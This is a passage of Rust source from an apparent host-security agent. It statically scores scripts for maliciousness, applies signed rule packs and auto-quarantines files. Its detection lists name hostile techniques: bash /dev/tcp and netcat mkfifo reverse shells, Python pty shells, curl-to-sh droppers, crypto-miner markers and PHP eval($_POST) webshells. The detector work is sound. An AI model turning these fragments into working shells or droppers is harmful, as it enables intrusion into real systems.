use crate::quarantine::{list_quarantined_files, quarantine_file_with_scan_root, QuarantineEntry};
use crate::storage::SqliteStore;
use base64::Engine;
use chrono::{DateTime, Utc};
use sentinel_core::control_plane::{is_forbidden_forensic_file_path, sha256_hex};
use sentinel_core::knowledge_pack::{
    builtin_knowledge_rules, is_forbidden_quarantine_path, simhash_hamming_distance,
    validate_knowledge_rule, verify_knowledge_pack_ed25519, KnowledgePack, KnowledgeRule,
    SignedKnowledgePackEnvelope, DEFAULT_AUTO_QUARANTINE_THRESHOLD, KNOWLEDGE_PACK_SCHEMA_VERSION,
};
use sentinel_core::{evidence_value, upsert_evidence, Finding, SentinelConfig, SentinelResult};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::{BTreeMap, HashMap};
use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};
use tracing::{debug, info, warn};

const KNOWLEDGE_PACK_LKG_RULE_ID: &str = "knowledge_pack_lkg";
const LOCAL_BRAIN_STATS_RULE_ID: &str = "local_brain_stats";
const RESTORED_TRUST_HASHES_RULE_ID: &str = "quarantine_restored_trust_hashes";
const LOCAL_BRAIN_STATUS_FILENAME: &str = "local-brain-status.json";

const MAX_DNA_READ_BYTES: usize = 256 * 1024;
const MAX_CORPUS_BYTES: usize = 384 * 1024;
const MAX_RESTORED_TRUST_HASHES: usize = 256;
const NON_HUMAN_BENIGN_DNA_VETO_SCORE: u8 = 45;

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct PersistedKnowledgePackState {
    #[serde(default)]
    pub envelope: Option<SignedKnowledgePackEnvelope>,
    #[serde(default)]
    pub synced_at: Option<DateTime<Utc>>,
    #[serde(default)]
    pub last_error: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct LocalBrainStats {
    pub total_evaluated: u64,
    pub benign_suppressed: u64,
    pub malicious_quarantined: u64,
    pub malicious_escalated: u64,
    pub dna_analyzed_files: u64,
    #[serde(default)]
    pub last_evaluated_at: Option<DateTime<Utc>>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct LocalBrainStatusSnapshot {
    pub pack_version: u64,
    pub pack_label: String,
    pub pack_sha256: String,
    pub rules_count: usize,
    pub auto_quarantine_enabled: bool,
    pub auto_quarantine_threshold: u8,
    #[serde(default)]
    pub synced_at: Option<DateTime<Utc>>,
    #[serde(default)]
    pub last_error: String,
    pub stats: LocalBrainStats,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScriptDnaReport {
    pub path: String,
    pub sha256: String,
    pub simhash: String,
    pub size_bytes: u64,
    pub entropy_x100: u16,
    pub max_line_len: usize,
    pub deobfuscation_layers: u8,
    pub script_kind: String,
    pub sources: Vec<String>,
    pub sinks: Vec<String>,
    pub obfuscation_flags: Vec<String>,
    pub threat_markers: Vec<String>,
    pub liteguard_managed: bool,
    pub malicious_score: u8,
    pub confidence_summary: String,
    #[serde(skip)]
    pub normalized_corpus: String,
}

#[derive(Debug, Clone, Default)]
pub struct LocalBrainEvaluationReport {
    pub evaluated_count: usize,
    pub benign_suppressed_count: usize,
    pub auto_quarantined_count: usize,
    pub escalated_count: usize,
    pub dna_analyzed_count: usize,
}

fn status_snapshot_path(config: &SentinelConfig) -> PathBuf {
    config
        .storage
        .path
        .parent()
        .map(|p| p.join(LOCAL_BRAIN_STATUS_FILENAME))
        .unwrap_or_else(|| PathBuf::from(LOCAL_BRAIN_STATUS_FILENAME))
}

pub fn load_lkg_knowledge_pack(
    store: &SqliteStore,
) -> SentinelResult<PersistedKnowledgePackState> {
    Ok(store
        .load_rule_state::<PersistedKnowledgePackState>(KNOWLEDGE_PACK_LKG_RULE_ID)?
        .unwrap_or_default())
}

pub fn load_local_brain_stats(store: &SqliteStore) -> SentinelResult<LocalBrainStats> {
    Ok(store
        .load_rule_state::<LocalBrainStats>(LOCAL_BRAIN_STATS_RULE_ID)?
        .unwrap_or_default())
}

pub fn load_restored_trust_hashes(store: &SqliteStore) -> BTreeMap<String, DateTime<Utc>> {
    store
        .load_rule_state::<BTreeMap<String, DateTime<Utc>>>(RESTORED_TRUST_HASHES_RULE_ID)
        .ok()
        .flatten()
        .unwrap_or_default()
}

pub fn record_restored_trust_hash(
    _config: &SentinelConfig,
    store: Option<&SqliteStore>,
    sha256: &str,
) {
    let clean = sha256.trim().to_ascii_lowercase();
    if clean.len() != 64 {
        return;
    }
    let Some(store) = store else {
        return;
    };
    let mut map = load_restored_trust_hashes(store);
    map.insert(clean, Utc::now());
    while map.len() > MAX_RESTORED_TRUST_HASHES {
        if let Some(oldest_key) = map
            .iter()
            .min_by_key(|(_, ts)| *ts)
            .map(|(k, _)| k.clone())
        {
            map.remove(&oldest_key);
        } else {
            break;
        }
    }
    let _ = store.save_rule_state(RESTORED_TRUST_HASHES_RULE_ID, &map);
}

pub fn save_verified_knowledge_pack(
    config: &SentinelConfig,
    store: &SqliteStore,
    envelope: SignedKnowledgePackEnvelope,
    pinned_pub_hex: &str,
) -> Result<u64, String> {
    verify_knowledge_pack_ed25519(&envelope, pinned_pub_hex)?;
    let version = envelope.pack.pack_version;
    let state = PersistedKnowledgePackState {
        envelope: Some(envelope),
        synced_at: Some(Utc::now()),
        last_error: String::new(),
    };
    store
        .save_rule_state(KNOWLEDGE_PACK_LKG_RULE_ID, &state)
        .map_err(|e| format!("failed to persist knowledge pack LKG: {e}"))?;
    let stats = load_local_brain_stats(store).unwrap_or_default();
    write_status_snapshot(config, &state, &stats);
    Ok(version)
}

pub fn touch_knowledge_pack_sync(
    config: &SentinelConfig,
    store: &SqliteStore,
    last_error: Option<&str>,
) {
    let mut state = load_lkg_knowledge_pack(store).unwrap_or_default();
    if let Some(err) = last_error {
        state.last_error = err.to_string();
    } else {
        state.synced_at = Some(Utc::now());
        state.last_error.clear();
    }
    let _ = store.save_rule_state(KNOWLEDGE_PACK_LKG_RULE_ID, &state);
    let stats = load_local_brain_stats(store).unwrap_or_default();
    write_status_snapshot(config, &state, &stats);
}

fn effective_pack_from_state(state: &PersistedKnowledgePackState) -> KnowledgePack {
    let builtin = builtin_knowledge_rules();
    let mut merged: BTreeMap<String, KnowledgeRule> = BTreeMap::new();
    for rule in builtin {
        merged.insert(rule.id.clone(), rule);
    }
    if let Some(env) = &state.envelope {
        for rule in &env.pack.rules {
            if validate_knowledge_rule(rule).is_ok() {
                merged.insert(rule.id.clone(), rule.clone());
            }
        }
        return KnowledgePack {
            schema_version: env.pack.schema_version,
            pack_version: env.pack.pack_version,
            pack_label: env.pack.pack_label.clone(),
            issued_at: env.pack.issued_at.clone(),
            auto_quarantine_enabled: env.pack.auto_quarantine_enabled,
            auto_quarantine_threshold: env.pack.auto_quarantine_threshold.clamp(90, 100),
            rules: merged.into_values().collect(),
        };
    }
    KnowledgePack {
        schema_version: KNOWLEDGE_PACK_SCHEMA_VERSION,
        pack_version: 0,
        pack_label: "builtin-v0.9.0".to_string(),
        issued_at: "2026-12-22T00:00:00Z".to_string(),
        auto_quarantine_enabled: true,
        auto_quarantine_threshold: DEFAULT_AUTO_QUARANTINE_THRESHOLD,
        rules: merged.into_values().collect(),
    }
}

fn write_status_snapshot(
    config: &SentinelConfig,
    state: &PersistedKnowledgePackState,
    stats: &LocalBrainStats,
) {
    let effective = effective_pack_from_state(state);
    let active_rules = effective.rules.iter().filter(|r| r.enabled).count();
    let snap = LocalBrainStatusSnapshot {
        pack_version: effective.pack_version,
        pack_label: effective.pack_label,
        pack_sha256: state
            .envelope
            .as_ref()
            .map(|e| e.sha256.clone())
            .unwrap_or_default(),
        rules_count: active_rules,
        auto_quarantine_enabled: effective.auto_quarantine_enabled,
        auto_quarantine_threshold: effective.auto_quarantine_threshold,
        synced_at: state.synced_at,
        last_error: state.last_error.clone(),
        stats: stats.clone(),
    };
    let path = status_snapshot_path(config);
    if let Some(parent) = path.parent() {
        let _ = fs::create_dir_all(parent);
    }
    if let Ok(serialized) = serde_json::to_string_pretty(&snap) {
        let _ = fs::write(&path, serialized);
    }
}

/// Lightweight heartbeat snapshot of local brain state (never requires SQLite handle).
pub fn collect_local_brain_status_json(config: &SentinelConfig) -> Value {
    let path = status_snapshot_path(config);
    let snap = fs::read_to_string(&path)
        .ok()
        .and_then(|raw| serde_json::from_str::<LocalBrainStatusSnapshot>(&raw).ok())
        .unwrap_or_else(|| {
            let builtin = builtin_knowledge_rules();
            LocalBrainStatusSnapshot {
                pack_version: 0,
                pack_label: "builtin-v0.9.0".to_string(),
                pack_sha256: String::new(),
                rules_count: builtin.iter().filter(|r| r.enabled).count(),
                auto_quarantine_enabled: true,
                auto_quarantine_threshold: DEFAULT_AUTO_QUARANTINE_THRESHOLD,
                synced_at: None,
                last_error: String::new(),
                stats: LocalBrainStats::default(),
            }
        });
    serde_json::to_value(snap).unwrap_or_else(|_| json!({}))
}

/// Lightweight heartbeat snapshot of Agent quarantine vault entries.
pub fn collect_quarantine_summary_json(config: &SentinelConfig) -> Value {
    let entries: Vec<QuarantineEntry> = list_quarantined_files(config).unwrap_or_default();
    let active_count = entries.iter().filter(|e| e.status == "quarantined").count();
    let restored_count = entries.iter().filter(|e| e.status == "restored").count();
    let items: Vec<Value> = entries
        .into_iter()
        .take(30)
        .map(|e| {
            json!({
                "id": e.id,
                "original_path": e.original_path,
                "sha256": e.sha256,
                "size_bytes": e.size_bytes,
                "original_mode_octal": e.original_mode_octal,
                "reason": e.reason,
                "rule_id": e.rule_id,
                "status": e.status,
                "quarantined_at": e.quarantined_at,
                "restored_at": e.restored_at,
            })
        })
        .collect();
    json!({
        "active_count": active_count,
        "restored_count": restored_count,
        "entries": items,
    })
}

/// Pure-static Script DNA analysis (zero execution, bounded <= 256 KiB read, 3-layer static de-obfuscation).
pub fn analyze_script_dna(path: &Path) -> Option<ScriptDnaReport> {
    let path_str = path.to_string_lossy().replace('\\', "/");
    if is_forbidden_forensic_file_path(&path_str) {
        return None;
    }
    let meta = fs::symlink_metadata(path).ok()?;
    if meta.file_type().is_symlink() || !meta.is_file() {
        return None;
    }
    let size_bytes = meta.len();
    let mut file = fs::File::open(path).ok()?;
    let mut raw = Vec::with_capacity((size_bytes as usize).min(MAX_DNA_READ_BYTES));
    file.by_ref()
        .take(MAX_DNA_READ_BYTES as u64)
        .read_to_end(&mut raw)
        .ok()?;
    if raw.is_empty() {
        return None;
    }
    // Skip clearly binary ELF/image/archive payloads for script token analysis (still compute hash if needed).
    if raw.starts_with(b"\x7fELF")
        || raw.starts_with(b"\x89PNG")
        || raw.starts_with(b"\xff\xd8\xff")
        || raw.starts_with(b"PK\x03\x04")
        || raw.starts_with(b"\x1f\x8b\x08")
    {
        return None;
    }

    let sha256 = sha256_hex(&raw);
    let text = String::from_utf8_lossy(&raw).to_string();
    Some(analyze_script_dna_from_text(&path_str, &sha256, size_bytes, &text))
}

pub fn analyze_script_dna_from_text(
    path_str: &str,
    sha256: &str,
    size_bytes: u64,
    text: &str,
) -> ScriptDnaReport {
    let entropy_x100 = shannon_entropy_x100(text.as_bytes());
    let max_line_len = text.lines().map(str::len).max().unwrap_or(0);
    let lower_original = text.to_ascii_lowercase();
    let script_kind = detect_script_kind(path_str, &lower_original);

    // 3-layer pure static de-obfuscation
    let mut deobfuscation_layers: u8 = 0;
    let mut decoded_chunks: Vec<String> = Vec::new();
    let mut obfuscation_flags: Vec<String> = Vec::new();

    if let Some(unescaped) = decode_hex_and_chr_escapes(text) {
        if !unescaped.is_empty() {
            deobfuscation_layers = deobfuscation_layers.saturating_add(1);
            obfuscation_flags.push("hex_or_chr_escape".to_string());
            decoded_chunks.push(unescaped.to_ascii_lowercase());
        }
    }

    let pass1_b64 = extract_and_decode_base64_blobs(text);
    if !pass1_b64.is_empty() {
        deobfuscation_layers = deobfuscation_layers.saturating_add(1);
        let joined1 = pass1_b64.join("\n");
        let pass2_b64 = extract_and_decode_base64_blobs(&joined1);
        decoded_chunks.push(joined1.to_ascii_lowercase());
        if !pass2_b64.is_empty() {
            deobfuscation_layers = deobfuscation_layers.saturating_add(1);
            obfuscation_flags.push("multi_layer_base64".to_string());
            decoded_chunks.push(pass2_b64.join("\n").to_ascii_lowercase());
        }
    }

    let decoded_only = decoded_chunks.join("\n");
    let mut normalized_corpus = lower_original.clone();
    if !decoded_only.is_empty() {
        normalized_corpus.push('\n');
        normalized_corpus.push_str(&decoded_only);
    }
    if normalized_corpus.len() > MAX_CORPUS_BYTES {
        normalized_corpus.truncate(MAX_CORPUS_BYTES);
    }

    let simhash = compute_script_simhash(&normalized_corpus);
    let liteguard_managed = lower_original.contains("liteguard dangerous command guard")
        || lower_original.contains("# liteguard ")
        || path_str.to_ascii_lowercase().contains("99-liteguard-cmd-guard");

    // Detect obfuscation markers
    for (needle, flag) in [
        ("base64_decode", "base64_decode"),
        ("gzinflate", "gzinflate"),
        ("gzuncompress", "gzuncompress"),
        ("str_rot13", "str_rot13"),
        ("openssl_decrypt", "openssl_decrypt"),
        ("fromcharcode", "from_char_code"),
        ("base64 -d", "shell_base64_decode"),
        ("base64 --decode", "shell_base64_decode"),
    ] {
        if normalized_corpus.contains(needle) && !obfuscation_flags.iter().any(|f| f == flag) {
            obfuscation_flags.push(flag.to_string());
        }
    }
    if entropy_x100 >= 560 && size_bytes >= 256 {
        obfuscation_flags.push("high_entropy".to_string());
    }
    if max_line_len >= 1200 {
        obfuscation_flags.push("ultra_long_line".to_string());
    }

    // Detect untrusted input sources
    let mut sources = Vec::new();
    for (needle, label) in [
        ("$_post", "$_POST"),
        ("$_get", "$_GET"),
        ("$_request", "$_REQUEST"),
        ("$_cookie", "$_COOKIE"),
        ("php://input", "php://input"),
        ("request.getparameter", "request.getParameter"),
        ("http_user_agent", "HTTP_USER_AGENT"),
    ] {
        if normalized_corpus.contains(needle) {
            sources.push(label.to_string());
        }
    }

    // Detect dangerous execution sinks
    let mut sinks = Vec::new();
    for (needle, label) in [
        ("eval(", "eval"),
        ("@eval(", "eval"),
        ("assert(", "assert"),
        ("@assert(", "assert"),
        ("system(", "system"),
        ("passthru(", "passthru"),
        ("shell_exec(", "shell_exec"),
        ("proc_open(", "proc_open"),
        ("popen(", "popen"),
        ("create_function(", "create_function"),
        ("call_user_func(", "call_user_func"),
        ("runtime.getruntime().exec", "Runtime.exec"),
        ("pty.spawn", "pty.spawn"),
    ] {
        if normalized_corpus.contains(needle) && !sinks.iter().any(|s| s == label) {
            sinks.push(label.to_string());
        }
    }

    // Detect concrete high-signal malware / backdoor / miner markers
    let mut threat_markers = Vec::new();
    let compact_corpus: String = normalized_corpus
        .chars()
        .filter(|c| !c.is_ascii_whitespace())
        .collect();

    if normalized_corpus.contains("/dev/tcp/")
        && (normalized_corpus.contains("bash -i")
            || normalized_corpus.contains("sh -i")
            || normalized_corpus.contains("0>&1")
            || normalized_corpus.contains(">&/dev/tcp/")
            || normalized_corpus.contains(">& /dev/tcp/"))
    {
        threat_markers.push("dev_tcp_revshell".to_string());
    }
    if normalized_corpus.contains("socket.socket")
        && normalized_corpus.contains("os.dup2")
        && (normalized_corpus.contains("pty.spawn")
            || normalized_corpus.contains("/bin/sh")
            || normalized_corpus.contains("/bin/bash"))
    {
        threat_markers.push("python_pty_revshell".to_string());
    }
    if normalized_corpus.contains("mkfifo")
        && (normalized_corpus.contains("/bin/sh")
            || normalized_corpus.contains("/bin/bash")
            || normalized_corpus.contains("nc ")
            || normalized_corpus.contains("ncat "))
    {
        threat_markers.push("nc_mkfifo_revshell".to_string());
    }
    if (normalized_corpus.contains("curl ") || normalized_corpus.contains("wget "))
        && (normalized_corpus.contains("| sh")
            || normalized_corpus.contains("| bash")
            || normalized_corpus.contains("|sh")
            || normalized_corpus.contains("|bash"))
        && (path_str.starts_with("/tmp/")
            || path_str.starts_with("/dev/shm/")
            || normalized_corpus.contains("chmod +x")
            || normalized_corpus.contains("base64 -d"))
    {
        threat_markers.push("remote_pipe_dropper".to_string());
    }
    if (normalized_corpus.contains("stratum+tcp://")
        || normalized_corpus.contains("stratum+ssl://"))
        && (normalized_corpus.contains("xmrig")
            || normalized_corpus.contains("--donate-level")
            || normalized_corpus.contains("cryptonight")
            || normalized_corpus.contains("randomx"))
    {
        threat_markers.push("stratum_crypto_miner".to_string());
    }
    if normalized_corpus.contains("kdevtmpfsi")
        || normalized_corpus.contains("kinsing")
        || normalized_corpus.contains("c3pool.com")
    {
        threat_markers.push("known_miner_family".to_string());
    }
    if compact_corpus.contains("eval($_post")
        || compact_corpus.contains("eval($_request")
        || compact_corpus.contains("eval($_get")
        || compact_corpus.contains("eval($_cookie")
        || compact_corpus.contains("assert($_post")
        || compact_corpus.contains("assert($_request")
        || compact_corpus.contains("eval(base64_decode(")
        || compact_corpus.contains("eval(gzinflate(")
        || compact_corpus.contains("eval(openssl_decrypt(")
        || compact_corpus.contains("system($_post")
        || compact_corpus.contains("system($_get")
        || compact_corpus.contains("system($_request")
        || compact_corpus.contains("passthru($_post")
        || compact_corpus.contains("shell_exec($_post")
        || compact_corpus.contains("shell_exec($_get")
    {
        threat_markers.push("direct_webshell_exec".to_string());
    }
    if normalized_corpus.contains("ld_preload")
        && (normalized_corpus.contains("/tmp/") || normalized_corpus.contains("/dev/shm/"))
    {
        threat_markers.push("ld_preload_tmp_hijack".to_string());
    }

    // Did static de-obfuscation reveal hidden dangerous sinks not visible in raw plaintext?
    let hidden_payload_revealed = !decoded_only.is_empty()
        && (decoded_only.contains("eval(")
            || decoded_only.contains("system(")
            || decoded_only.contains("shell_exec(")
            || decoded_only.contains("passthru(")
            || decoded_only.contains("/dev/tcp/")
            || decoded_only.contains("pty.spawn")
            || decoded_only.contains("stratum+tcp://"))
        && !(lower_original.contains("eval(") && lower_original.contains("/dev/tcp/"));

    // Compute calibrated 0..=100 malicious score.
    // Note: normal CMS PHP with base64_decode + file_put_contents (no exec sink!) stays <= 25.
    let mut score: i32 = 0;

    if threat_markers.iter().any(|m| {
        matches!(
            m.as_str(),
            "dev_tcp_revshell"
                | "python_pty_revshell"
                | "nc_mkfifo_revshell"
                | "stratum_crypto_miner"
                | "known_miner_family"
        )
    }) {
        score = score.max(98);
    }
    if threat_markers.iter().any(|m| m == "direct_webshell_exec") {
        score = score.max(97);
    }
    if threat_markers.iter().any(|m| m == "remote_pipe_dropper") {
        score = score.max(96);
    }
    if threat_markers.iter().any(|m| m == "ld_preload_tmp_hijack") {
        score = score.max(94);
    }

    // Source -> Sink taint score for PHP/JSP scripts
    let has_source = !sources.is_empty();
    let has_strong_sink = sinks.iter().any(|s| {
        matches!(
            s.as_str(),
            "eval"
                | "assert"
                | "system"
                | "passthru"
                | "shell_exec"
                | "proc_open"
                | "popen"
                | "create_function"
                | "Runtime.exec"
        )
    });
    let has_obfuscation = obfuscation_flags.iter().any(|f| {
        matches!(
            f.as_str(),
            "base64_decode"
                | "gzinflate"
                | "gzuncompress"
                | "str_rot13"
                | "openssl_decrypt"
                | "hex_or_chr_escape"
                | "multi_layer_base64"
        )
    });

    if has_source && has_strong_sink && has_obfuscation {
        score = score.max(96);
    } else if has_source && has_strong_sink {
        score = score.max(82);
    } else if has_strong_sink && has_obfuscation && (entropy_x100 >= 530 || deobfuscation_layers >= 1) {
        score = score.max(85);
    } else if has_strong_sink {
        score = score.max(35);
    } else if has_obfuscation {
        // Obfuscation / base64_decode alone WITHOUT exec sink (e.g. favicon upload, TwoNav) stays low!
        score = score.max(15);
    }

    if hidden_payload_revealed {
        score = (score + 35).min(99);
        if !threat_markers.iter().any(|m| m == "hidden_deobfuscated_payload") {
            threat_markers.push("hidden_deobfuscated_payload".to_string());
        }
    }

    if (path_str.starts_with("/tmp/") || path_str.starts_with("/dev/shm/"))
        && (has_strong_sink || !threat_markers.is_empty())
    {
        score = (score + 8).min(99);
    }

    let malicious_score = score.clamp(0, 100) as u8;
    let confidence_summary = if malicious_score >= 95 {
        format!(
            "本地脚本 DNA 引擎高确定性判定为恶意 ({malicious_score}%)：命中特征 [{}]",
            if threat_markers.is_empty() {
                format!("sources={:?} -> sinks={:?} + obfuscation", sources, sinks)
            } else {
                threat_markers.join(", ")
            }
        )
    } else if malicious_score >= 60 {
        format!(
            "本地脚本 DNA 引擎判定为可疑 ({malicious_score}%)：输入源 {:?}，执行点 {:?}，混淆标记 {:?}",
            sources, sinks, obfuscation_flags
        )
    } else {
        format!(
            "本地脚本 DNA 引擎未发现高危恶意特征（得分 {malicious_score}%，熵值 {:.2}）",
            f64::from(entropy_x100) / 100.0
        )
    };

    ScriptDnaReport {
        path: path_str.to_string(),
        sha256: sha256.to_string(),
        simhash,
        size_bytes,
        entropy_x100,
        max_line_len,
        deobfuscation_layers,
        script_kind,
        sources,
        sinks,
        obfuscation_flags,
        threat_markers,
        liteguard_managed,
        malicious_score,
        confidence_summary,
        normalized_corpus,
    }
}

/// Evaluate scan findings locally with zero external LLM calls:
/// 1) Runs static Script DNA on file-backed findings.
/// 2) Evaluates merged Knowledge Pack rules in strict priority order (human_locked=100 > builtin=80 > remote_feed=78 > ai_distilled=75).
/// 3) Suppresses verified benign noise (>= 90%, never CHAIN-001, and never overrides malicious DNA unless human_locked).
/// 4) Losslessly auto-quarantines >= threshold (default 95%) malicious scripts outside protected OS directories.
pub fn evaluate_findings_with_local_brain(
    findings: &mut Vec<Finding>,
    config: &SentinelConfig,
    store: Option<&SqliteStore>,
    scan_root: &Path,
    allow_auto_quarantine: bool,
) -> LocalBrainEvaluationReport {
    let mut eval_report = LocalBrainEvaluationReport::default();
    if findings.is_empty() {
        return eval_report;
    }

    let persisted = store
        .and_then(|s| load_lkg_knowledge_pack(s).ok())
        .unwrap_or_default();
    let pack = effective_pack_from_state(&persisted);
    let node_id = store
        .and_then(|s| crate::panel::load_v2_credentials(config, s).ok().flatten())
        .map(|c| c.node_id)
        .unwrap_or_default();
    let restored_trust = store
        .map(load_restored_trust_hashes)
        .unwrap_or_default();

    let mut active_rules: Vec<&KnowledgeRule> = pack
        .rules
        .iter()
        .filter(|r| {
            r.enabled
                && (r.scope_node_id.trim().is_empty()
                    || (!node_id.is_empty() && r.scope_node_id == node_id))
        })
        .collect();
    active_rules.sort_by(|a, b| {
        b.priority
            .cmp(&a.priority)
            .then_with(|| b.override_lock.cmp(&a.override_lock))
            .then_with(|| b.confidence.cmp(&a.confidence))
            .then_with(|| a.id.cmp(&b.id))
    });

    let mut dna_cache: HashMap<PathBuf, Option<ScriptDnaReport>> = HashMap::new();
    let mut retained = Vec::with_capacity(findings.len());
    let mut stats = store
        .and_then(|s| load_local_brain_stats(s).ok())
        .unwrap_or_default();

    for mut finding in findings.drain(..) {
        eval_report.evaluated_count += 1;
        stats.total_evaluated = stats.total_evaluated.saturating_add(1);

        let candidate_path = extract_candidate_file_path(&finding);
        let resolved_path = candidate_path.as_deref().map(|raw| {
            if scan_root == Path::new("/") {
                PathBuf::from(raw)
            } else {
                crate::utils::fs::resolve_under_root(scan_root, Path::new(raw))
            }
        });

        let dna = if let Some(ref p) = resolved_path {
            if let Some(cached) = dna_cache.get(p) {
                cached.clone()
            } else {
                let res = analyze_script_dna(p);
                if res.is_some() {
                    eval_report.dna_analyzed_count += 1;
                    stats.dna_analyzed_files = stats.dna_analyzed_files.saturating_add(1);
                }
                dna_cache.insert(p.clone(), res.clone());
                res
            }
        } else {
            None
        };

        if let Some(ref report) = dna {
            upsert_evidence(&mut finding.evidence, "script_dna_sha256", &report.sha256);
            upsert_evidence(&mut finding.evidence, "script_dna_simhash", &report.simhash);
            upsert_evidence(
                &mut finding.evidence,
                "script_dna_entropy",
                format!("{:.2}", f64::from(report.entropy_x100) / 100.0),
            );
            upsert_evidence(
                &mut finding.evidence,
                "script_dna_score",
                report.malicious_score.to_string(),
            );
            if !report.threat_markers.is_empty() {
                upsert_evidence(
                    &mut finding.evidence,
                    "script_dna_markers",
                    report.threat_markers.join(", "),
                );
            }
        }

        // Evaluate sorted knowledge rules
        let mut matched_rule: Option<&KnowledgeRule> = None;
        for rule in &active_rules {
            if !rule_matches_finding(rule, &finding, candidate_path.as_deref(), dna.as_ref()) {
                continue;
            }
            // Anti-bypass invariant: non-human-locked benign rules cannot suppress a file with malicious DNA >= 45.
            if (rule.verdict == "benign" || rule.action == "suppress_noise")
                && !rule.override_lock
                && dna
                    .as_ref()
                    .is_some_and(|d| d.malicious_score >= NON_HUMAN_BENIGN_DNA_VETO_SCORE)
            {
                debug!(
                    rule_id = %rule.id,
                    finding_rule = %finding.rule_id,
                    "benign rule vetoed by malicious Script DNA score"
                );
                continue;
            }
            matched_rule = Some(*rule);
            break;
        }

        let decision = if let Some(rule) = matched_rule {
            Some((
                rule.verdict.clone(),
                rule.confidence,
                rule.action.clone(),
                rule.id.clone(),
                if rule.explanation_zh.trim().is_empty() {
                    rule.title.clone()
                } else {
                    rule.explanation_zh.clone()
                },
                rule.override_lock,
            ))
        } else if let Some(ref d) = dna {
            if d.malicious_score >= pack.auto_quarantine_threshold {
                Some((
                    "malicious".to_string(),
                    d.malicious_score,
                    "auto_quarantine".to_string(),
                    "dna-heuristic".to_string(),
                    d.confidence_summary.clone(),
                    false,
                ))
            } else if d.malicious_score >= 60 {
                Some((
                    "suspicious".to_string(),
                    d.malicious_score,
                    "escalate_alert".to_string(),
                    "dna-heuristic".to_string(),
                    d.confidence_summary.clone(),
                    false,
                ))
            } else {
                None
            }
        } else {
            None
        };

        let Some((verdict, confidence, action, rule_ref, reason, _override_lock)) = decision else {
            retained.push(finding);
            continue;
        };

        // 1. Verified benign noise suppression (offline zero-noise)
        if verdict == "benign"
            && action == "suppress_noise"
            && confidence >= 90
            && finding.rule_id != "CHAIN-001"
        {
            eval_report.benign_suppressed_count += 1;
            stats.benign_suppressed = stats.benign_suppressed.saturating_add(1);
            debug!(
                finding_rule = %finding.rule_id,
                subject = %finding.subject,
                kb_rule = %rule_ref,
                "local brain suppressed verified benign finding offline"
            );
            continue;
        }

        upsert_evidence(&mut finding.evidence, "local_brain_verdict", &verdict);
        upsert_evidence(
            &mut finding.evidence,
            "local_brain_confidence",
            confidence.to_string(),
        );
        upsert_evidence(&mut finding.evidence, "local_brain_rule_id", &rule_ref);
        upsert_evidence(&mut finding.evidence, "local_brain_reason", &reason);

        // 2. Lossless Auto-Quarantine for high-certainty malicious scripts (>= threshold, default 95%)
        if verdict == "malicious"
            && action == "auto_quarantine"
            && allow_auto_quarantine
            && pack.auto_quarantine_enabled
            && confidence >= pack.auto_quarantine_threshold
        {
            let file_sha = dna.as_ref().map(|d| d.sha256.as_str()).unwrap_or("");
            let is_restored_trusted = !file_sha.is_empty() && restored_trust.contains_key(file_sha);
            let is_liteguard_managed = dna.as_ref().is_some_and(|d| d.liteguard_managed);
            let target_rel = candidate_path.as_deref().unwrap_or("");

            if is_restored_trusted {
                upsert_evidence(
                    &mut finding.evidence,
                    "local_brain_action",
                    "quarantine_skipped_restored_trust",
                );
            } else if is_liteguard_managed || is_forbidden_quarantine_path(target_rel) {
                upsert_evidence(
                    &mut finding.evidence,
                    "local_brain_action",
                    "quarantine_skipped_protected_path",
                );
                eval_report.escalated_count += 1;
                stats.malicious_escalated = stats.malicious_escalated.saturating_add(1);
            } else if let Some(ref actual_file) = resolved_path {
                match quarantine_file_with_scan_root(
                    config,
                    scan_root,
                    actual_file,
                    &format!("[LocalBrain {rule_ref} {confidence}%] {reason}"),
                    &finding.rule_id,
                ) {
                    Ok(entry) => {
                        eval_report.auto_quarantined_count += 1;
                        stats.malicious_quarantined = stats.malicious_quarantined.saturating_add(1);
                        upsert_evidence(
                            &mut finding.evidence,
                            "local_brain_action",
                            "auto_quarantined",
                        );
                        upsert_evidence(&mut finding.evidence, "quarantine_entry_id", &entry.id);
                        upsert_evidence(
                            &mut finding.evidence,
                            "quarantine_original_path",
                            &entry.original_path,
                        );
                        upsert_evidence(&mut finding.evidence, "quarantine_sha256", &entry.sha256);
                        finding.impact.insert(
                            0,
                            format!(
                                "已由本地安全引擎无损隔离（置信度 {confidence}%，隔离编号 {}，可随时一键还原）",
                                entry.id
                            ),
                        );
                        info!(
                            entry_id = %entry.id,
                            original_path = %entry.original_path,
                            kb_rule = %rule_ref,
                            confidence,
                            "local brain auto-quarantined malicious script losslessly"
                        );
                    }
                    Err(err) => {
                        eval_report.escalated_count += 1;
                        stats.malicious_escalated = stats.malicious_escalated.saturating_add(1);
                        upsert_evidence(
                            &mut finding.evidence,
                            "local_brain_action",
                            "quarantine_failed_escalated",
                        );
                        upsert_evidence(
                            &mut finding.evidence,
                            "quarantine_skip_reason",
                            err.to_string(),
                        );
                        warn!(
                            path = %actual_file.display(),
                            error = %err,
                            "local brain auto-quarantine skipped/failed; escalating finding"
                        );
                    }
                }
            } else {
                upsert_evidence(&mut finding.evidence, "local_brain_action", "escalate_alert");
                eval_report.escalated_count += 1;
                stats.malicious_escalated = stats.malicious_escalated.saturating_add(1);
            }
        } else {
            upsert_evidence(&mut finding.evidence, "local_brain_action", &action);
            if verdict == "malicious" || verdict == "suspicious" {
                eval_report.escalated_count += 1;
                stats.malicious_escalated = stats.malicious_escalated.saturating_add(1);
            }
        }

        retained.push(finding);
    }

    *findings = retained;
    stats.last_evaluated_at = Some(Utc::now());
    if let Some(store) = store {
        let _ = store.save_rule_state(LOCAL_BRAIN_STATS_RULE_ID, &stats);
        write_status_snapshot(config, &persisted, &stats);
    }
    eval_report
}

fn extract_candidate_file_path(finding: &Finding) -> Option<String> {
    for key in ["path", "file_path", "script_path", "target_path"] {
        if let Some(val) = evidence_value(&finding.evidence, key) {
            let trimmed = val.trim();
            if trimmed.starts_with('/') {
                return Some(trimmed.to_string());
            }
        }
    }
    let subj = finding.subject.trim();
    if subj.starts_with('/') {
        // Strip optional trailing detail after whitespace or colon
        let clean = subj.split_whitespace().next().unwrap_or(subj);
